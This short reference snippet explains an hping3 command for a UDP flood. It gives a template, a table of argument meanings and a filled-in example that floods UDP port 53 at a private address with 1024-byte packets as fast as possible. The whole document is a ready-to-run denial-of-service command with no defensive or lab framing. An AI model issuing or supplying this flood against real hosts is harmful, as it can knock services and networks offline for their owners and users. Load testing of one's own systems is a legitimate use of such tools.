hping3 --flood -p [port number] -d [packet size] [target ip] --udp
Argument	Meaning
hping3	Packet-generation tool
--flood	Sends packets as fast as possible
-p 53	Destination UDP port 53 (DNS)
-d 1024	Packet data size: 1024 bytes
192.168.0.0	Destination IP
--udp	Uses UDP packets

Example:::
 hping3 --flood -p 53 -d 1024 192.168.0.0 --udp 
